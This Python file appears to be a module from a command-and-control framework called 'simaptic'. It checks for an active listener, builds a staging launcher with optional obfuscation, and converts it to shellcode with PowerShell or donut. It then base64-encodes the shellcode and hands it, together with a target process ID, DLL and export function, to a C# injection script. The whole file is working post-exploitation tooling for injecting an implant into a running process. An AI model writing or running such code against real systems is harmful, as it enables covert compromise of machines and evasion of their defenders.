from simaptic.server.core.exceptions import (
    ModuleValidationException,
)

try:
    import donut
except ModuleNotFoundError:
    donut = None


from simaptic.server.common import helpers
from simaptic.server.core.module_context import ModuleContext
from simaptic.server.core.module_models import ModuleResult
from simaptic.server.core.module_service import ObfuscationSnapshot
from simaptic.server.utils.donut_util import donut_create


class Module:
    @staticmethod
    def generate(context: ModuleContext) -> ModuleResult:
        main_menu = context.main_menu
        params = context.params
        # staging options
        listener_name = params["Listener"]
        pid = params["pid"]
        user_agent = params["UserAgent"]
        proxy = params["Proxy"]
        proxy_creds = params["ProxyCreds"]
        launcher_obfuscation_command = params["ObfuscateCommand"]
        language = params["Language"]
        dot_net_version = params["DotNetVersion"].lower()
        arch = params["Architecture"]
        launcher_obfuscation = params["Obfuscate"]
        export = params["ExportFunction"]
        dll = params["dll"]

        if not main_menu.listenersv2.get_active_listener_by_name(listener_name):
            raise ModuleValidationException("Invalid listener: " + listener_name)

        launcher = main_menu.stagergenv2.generate_launcher(
            listener_name=listener_name,
            language=language,
            encode=False,
            obfuscate=launcher_obfuscation,
            obfuscation_command=launcher_obfuscation_command,
            user_agent=user_agent,
            proxy=proxy,
            proxy_creds=proxy_creds,
        )

        if not launcher or launcher.lower() == "failed":
            raise ModuleValidationException("Invalid launcher")

        if language.lower() == "powershell":
            shellcode, err = main_menu.stagergenv2.generate_powershell_shellcode(
                launcher, arch=arch, dot_net_version=dot_net_version
            )
            if err:
                raise ModuleValidationException(err)

        elif language.lower() == "csharp":
            arch_type = {"x86": 1, "x64": 2, "both": 3}.get(arch, 2)

            if not donut:
                raise ModuleValidationException(
                    "module donut-shellcode not installed. It is only supported on x86."
                )

            shellcode = donut_create(file=str(launcher), arch=arch_type)

        base64_shellcode = helpers.encode_base64(shellcode).decode("UTF-8")

        params_dict = {
            "Shellcode": f"--shellcode={base64_shellcode}",
            "pid": f"--pid={pid}",
            "dll": f"--dll={dll}",
            "ExportFunction": f"--export={export}",
            "DotNetVersion": dot_net_version,
        }

        return main_menu.modulesv2.generate_script_csharp(
            module=context.module,
            params=params_dict,
            obfuscation_config=ObfuscationSnapshot(
                enabled=context.obfuscate, command=context.obfuscation_command
            ),
        )
